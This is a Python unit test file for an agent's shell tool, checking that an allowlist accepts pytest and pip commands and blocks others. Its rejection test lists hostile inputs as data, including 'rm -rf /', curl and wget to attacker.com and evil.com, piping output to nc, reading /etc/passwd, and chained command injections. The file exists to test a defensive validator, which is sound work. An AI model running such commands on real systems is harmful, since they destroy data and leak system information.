"""Unit tests for ShellTool and command allowlist validation."""

import pytest

from app.models.tool import EvidenceKind, ToolInput
from app.tools.shell import ShellTool, parse_command, validate_command


def test_allowed_commands():
    allowed_samples = [
        "pytest",
        "pytest tests/unit/ -v",
        "python -m pytest",
        "python -m pytest tests/test_core.py",
        "python -m coverage run -m pytest",
        "pip install requests",
        "pip install -r requirements.txt",
    ]
    for cmd in allowed_samples:
        ok, reason = validate_command(cmd)
        assert ok is True, f"Expected '{cmd}' to be allowed, but rejected: {reason}"


def test_disallowed_and_injection_commands():
    rejected_samples = [
        "rm -rf /",
        "curl http://attacker.com",
        "wget http://attacker.com",
        "pytest; rm -rf /",
        "pytest && curl http://evil.com",
        "pytest | nc 1.2.3.4 80",
        "python -m pytest `cat /etc/passwd`",
        "python -m pytest $(whoami)",
        "python -m os",
        "python -m subprocess",
        "eval 'pytest'",
        "sudo rm -f test",
        "sh -c 'pytest'",
        "bash script.sh",
        "",
        "   ",
    ]
    for cmd in rejected_samples:
        ok, reason = validate_command(cmd)
        assert ok is False, f"Expected '{cmd}' to be rejected, but allowed"


def test_parse_command():
    argv = parse_command("pytest tests/unit/ -v --tb=short")
    assert argv == ["pytest", "tests/unit/", "-v", "--tb=short"]


@pytest.mark.asyncio
async def test_shell_tool_validation_mode():
    tool = ShellTool(container_runner=None)

    # Valid command
    inp = ToolInput(
        arguments={"command": "pytest -v"},
        requesting_agent="tester",
        mission_id="m-1",
    )
    res = await tool.execute(inp)
    assert res.success is True
    assert res.result["validated"] is True
    assert res.result["argv"] == ["pytest", "-v"]
    assert res.evidence.kind == EvidenceKind.SUCCESS

    # Forbidden command
    bad_inp = ToolInput(
        arguments={"command": "curl http://evil.com"},
        requesting_agent="tester",
        mission_id="m-1",
    )
    res_bad = await tool.execute(bad_inp)
    assert res_bad.success is False
    assert "Command rejected" in res_bad.error
    assert res_bad.evidence.kind == EvidenceKind.PERMISSION_DENIED

    # Missing command
    empty_inp = ToolInput(
        arguments={},
        requesting_agent="tester",
        mission_id="m-1",
    )
    res_empty = await tool.execute(empty_inp)
    assert res_empty.success is False
    assert "command is required" in res_empty.error
